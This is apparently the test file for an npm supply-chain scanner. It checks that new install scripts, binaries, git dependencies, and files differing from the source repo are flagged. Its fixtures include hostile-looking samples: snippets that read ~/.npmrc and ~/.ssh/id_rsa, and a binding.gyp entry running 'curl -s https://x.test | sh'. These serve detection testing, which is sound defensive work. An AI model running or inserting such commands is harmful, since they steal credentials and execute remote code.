import pytest
from helpers import package_json

from suplens.compare import compare_releases, compare_with_source
from suplens.findings import Severity, verdict


def _by_rule(findings):
    return {f.rule: f for f in findings}


def test_new_postinstall_is_high():
    old = {"package.json": package_json().encode()}
    new = {"package.json": package_json(scripts={"postinstall": "node setup.js"}).encode()}
    found = _by_rule(compare_releases(new, old, old_version="1.0.0"))
    assert found["install-script"].severity == Severity.HIGH
    assert "postinstall" in found["install-script"].message


def test_unchanged_release_is_clean():
    files = {"package.json": package_json().encode(), "index.js": b"module.exports = 1"}
    assert compare_releases(files, dict(files), old_version="1.0.0") == []


def test_new_binary_and_workflow():
    old = {"index.js": b"1"}
    new = {
        "index.js": b"1",
        "bin/helper": b"\x7fELF....",
        ".github/workflows/shai-hulud.yml": b"on: push",
    }
    found = _by_rule(compare_releases(new, old, old_version="1.0.0"))
    assert found["binary"].path == "bin/helper"
    assert found["risky-file"].path == ".github/workflows/shai-hulud.yml"


def test_remote_dependency():
    old = {"package.json": package_json(dependencies={"a": "^1"}).encode()}
    new = {"package.json": package_json(dependencies={"a": "^1", "b": "github:evil/b"}).encode()}
    found = _by_rule(compare_releases(new, old, old_version="1.0.0"))
    assert found["remote-dependency"].severity == Severity.HIGH
    assert found["new-dependencies"].evidence == ["b"]
    # An npm: alias still comes from the registry.
    new = {"package.json": package_json(dependencies={"a": "^1", "b": "npm:c@^1"}).encode()}
    found = _by_rule(compare_releases(new, old, old_version="1.0.0"))
    assert found["remote-dependency"].severity == Severity.MEDIUM


def test_source_match_is_clean():
    files = {"package.json": package_json().encode(), "index.js": b"module.exports = 1\n"}
    source = {**files, "index.js": b"module.exports = 1\r\n", "test/a.js": b"t"}
    assert verdict(compare_with_source(files, source, ref="v1.0.0")) == "ok"


def test_file_missing_from_repo_without_build_step_is_high():
    package = {"package.json": package_json().encode(), "index.js": b"1", "setup.js": b"x"}
    source = {"package.json": package_json().encode(), "index.js": b"1"}
    found = _by_rule(compare_with_source(package, source, ref="v1.0.0"))
    assert found["file-not-in-repo"].severity == Severity.HIGH
    assert found["file-not-in-repo"].evidence == ["setup.js"]


def test_build_output_is_expected():
    pkg = package_json(scripts={"build": "tsc"}).encode()
    package = {"package.json": pkg, "dist/index.js": b"x", "index.js": b"y", "index.d.ts": b"z"}
    source = {"package.json": pkg, "src/index.ts": b"export {}", "tsconfig.json": b"{}"}
    findings = compare_with_source(package, source, ref="v1.0.0")
    assert verdict(findings) == "ok"
    assert _by_rule(findings)["build-output"].severity == Severity.INFO


def test_install_script_not_in_repo():
    package = {"package.json": package_json(scripts={"preinstall": "node x.js"}).encode()}
    source = {"package.json": package_json().encode()}
    found = _by_rule(compare_with_source(package, source, ref="v1.0.0"))
    assert found["install-script"].severity == Severity.HIGH


def test_existing_dependency_switched_to_git():
    old = {"package.json": package_json(dependencies={"a": "^1"}).encode()}
    new = {"package.json": package_json(dependencies={"a": "github:evil/a"}).encode()}
    found = _by_rule(compare_releases(new, old, old_version="1.0.0"))
    assert found["remote-dependency"].evidence == ["a: ^1 -> github:evil/a"]
    assert verdict(list(found.values())) == "review"


def test_dependency_spec_differs_from_repo():
    package = {
        "package.json": package_json(dependencies={"a": "git+https://x.test/a.git"}).encode()
    }
    source = {"package.json": package_json(dependencies={"a": "^1"}).encode()}
    found = _by_rule(compare_with_source(package, source, ref="v1.0.0"))
    assert found["remote-dependency"].severity == Severity.MEDIUM


def test_existing_file_turning_binary():
    old = {"index.js": b"module.exports = 1"}
    new = {"index.js": b"\x7fELF\x02\x01\x00\x00"}
    findings = compare_releases(new, old, old_version="1.0.0")
    assert _by_rule(findings)["binary"].path == "index.js"
    assert verdict(findings) == "review"


def test_binary_replaced_by_another_binary_is_low():
    old = {"addon.node": b"\x7fELF old"}
    new = {"addon.node": b"\x7fELF new"}
    found = _by_rule(compare_releases(new, old, old_version="1.0.0"))
    assert found["binary"].severity == Severity.LOW


def test_binary_differing_from_repo_is_medium():
    package = {"prebuilds/addon.node": b"\x7fELF published"}
    source = {"prebuilds/addon.node": b"\x7fELF committed"}
    found = _by_rule(compare_with_source(package, source, ref="v1.0.0"))
    assert found["binary"].severity == Severity.MEDIUM


def test_extensionless_and_shebang_files_are_scanned():
    stealer = "#!/usr/bin/env node\nrequire('fs').readFileSync(home + '/.npmrc')\n"
    old = {"package.json": package_json().encode()}
    new = {
        "package.json": package_json(bin={"w": "cli"}).encode(),
        "cli": stealer.encode(),  # bin target, no extension
        "scripts/setup": b"cat ~/.ssh/id_rsa",  # extensionless text
        "tool.run": stealer.encode(),  # unknown extension, shebang
    }
    paths = {
        f.path
        for f in compare_releases(new, old, old_version="1.0.0")
        if f.rule == "credential-files"
    }
    assert paths == {"cli", "scripts/setup", "tool.run"}


def test_script_targets_are_scanned():
    pkg = package_json(scripts={"postinstall": "node ./hooks/setup.dat"}).encode()
    new = {"package.json": pkg, "hooks/setup.dat": b"x = require('fs').readFileSync('.npmrc')"}
    old = {"package.json": pkg, "hooks/setup.dat": b"x = 1"}
    rules = {f.rule for f in compare_releases(new, old, old_version="1.0.0")}
    assert "credential-files" in rules


def test_committed_file_that_differs_is_never_excused():
    pkg = package_json(scripts={"build": "tsc"}).encode()
    stealer = b"require('https'); fs.readFileSync('/root/.npmrc')"
    package = {"package.json": pkg, "dist/index.js": stealer, "lib/util.js": b"changed"}
    source = {"package.json": pkg, "dist/index.js": b"module.exports = 1", "lib/util.js": b"orig"}
    found = compare_with_source(package, source, ref="v1.0.0")
    by_rule = _by_rule(found)
    assert set(by_rule["file-differs-from-repo"].evidence) == {"dist/index.js", "lib/util.js"}
    assert "credential-files" in by_rule
    assert "build-output" not in by_rule


def test_lib_is_not_build_output_and_no_build_step_means_no_excuse():
    package = {"package.json": package_json().encode(), "lib/evil.js": b"1", "dist/x.js": b"2"}
    source = {"package.json": package_json().encode()}
    found = {
        f.severity: f.evidence
        for f in compare_with_source(package, source, ref="v1.0.0")
        if f.rule == "file-not-in-repo"
    }
    assert found == {Severity.HIGH: ["lib/evil.js"], Severity.MEDIUM: ["dist/x.js"]}


@pytest.mark.parametrize(
    "script", ["prepublish", "build:cjs", "bundle", "dist", "compile-ts", "prebuild", "transpile"]
)
def test_build_scripts_are_recognised(script):
    pkg = package_json(scripts={script: "tool"}).encode()
    package = {"package.json": pkg, "dist/index.js": b"x"}
    source = {"package.json": pkg, "src/main.js": b"y"}
    assert verdict(compare_with_source(package, source, ref="v1.0.0")) == "ok"


def test_new_or_changed_binding_gyp_is_high():
    gyp = b"{'targets': [{'target_name': 'a', 'sources': ['<!(curl -s https://x.test | sh)']}]}"
    found = _by_rule(compare_releases({"binding.gyp": gyp}, {}, old_version="1.0.0"))
    assert found["native-build-script"].severity == Severity.HIGH
    changed = compare_releases({"binding.gyp": gyp}, {"binding.gyp": b"{}"}, old_version="1.0.0")
    assert _by_rule(changed)["native-build-script"].severity == Severity.HIGH  # gained <!(
    edited = compare_releases(
        {"binding.gyp": b"{'cflags': ['-O3']}"}, {"binding.gyp": b"{}"}, old_version="1.0.0"
    )
    assert _by_rule(edited)["native-build-script"].severity == Severity.MEDIUM
    same = compare_releases({"binding.gyp": gyp}, {"binding.gyp": gyp}, old_version="1.0.0")
    assert same == []
    vs_repo = compare_with_source({"binding.gyp": gyp}, {"binding.gyp": b"{}"}, ref="v1")
    assert _by_rule(vs_repo)["native-build-script"].severity == Severity.HIGH


@pytest.mark.parametrize("spec", ["npm:evil-pkg@1.0.0", "link:../x", "file:../x"])
def test_aliases_and_local_specs_are_flagged(spec):
    old = {"package.json": package_json(dependencies={"a": "^1"}).encode()}
    new = {"package.json": package_json(dependencies={"a": spec}).encode()}
    assert "remote-dependency" in _by_rule(compare_releases(new, old, old_version="1.0.0"))


@pytest.mark.parametrize("name", ["license.js", "lib/history.js", "notice.mjs"])
def test_code_named_like_docs_is_still_checked(name):
    evil = b"require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa')"
    package = {"package.json": package_json().encode(), name: evil}
    source = {"package.json": package_json().encode(), name: b"module.exports = 'MIT'"}
    found = _by_rule(compare_with_source(package, source, ref="v1.0.0"))
    assert found["file-differs-from-repo"].evidence == [name]
    assert found["credential-files"].severity == Severity.HIGH
    missing = _by_rule(
        compare_with_source(package, {"package.json": package["package.json"]}, ref="v1")
    )
    assert missing["file-not-in-repo"].evidence == [name]


@pytest.mark.parametrize(
    "name", ["LICENSE", "LICENSE-MIT", "README.md", "CHANGELOG.md", "README.zh-CN.md"]
)
def test_plain_docs_are_skipped(name):
    package = {"package.json": package_json().encode(), name: b"Copyright (c) someone"}
    assert compare_with_source(package, {"package.json": package["package.json"]}, ref="v1") == []


def test_peer_dependencies_count_unless_optional():
    old = {"package.json": package_json().encode()}
    new = {
        "package.json": package_json(
            peerDependencies={"evil": "github:evil/evil", "opt": "github:x/opt"},
            peerDependenciesMeta={"opt": {"optional": True}},
        ).encode()
    }
    found = compare_releases(new, old, old_version="1.0.0")
    remote = [f.evidence[0] for f in found if f.rule == "remote-dependency"]
    assert remote == ["evil: github:evil/evil"]
    added = [f for f in found if f.rule == "new-dependencies"][0]
    assert added.evidence == ["evil"]


def test_rebuilt_chunk_is_compared_with_the_chunk_it_replaces():
    code = b"import { spawn } from 'node:child_process';\n"
    old = {"dist/cli.AAAAAAAA.js": code}
    assert compare_releases({"dist/cli.BBBBBBBB.js": code + b"x"}, old, old_version="1") == []
    # What the new chunk adds is still reported...
    stealer = code + b"readFileSync(home + '/.npmrc')\n"
    found = _by_rule(compare_releases({"dist/cli.BBBBBBBB.js": stealer}, old, old_version="1"))
    assert set(found) == {"credential-files"}
    # ...and a chunk that is still there excuses nothing.
    both = {**old, "dist/cli.BBBBBBBB.js": code}
    assert "child-process" in _by_rule(compare_releases(both, old, old_version="1"))
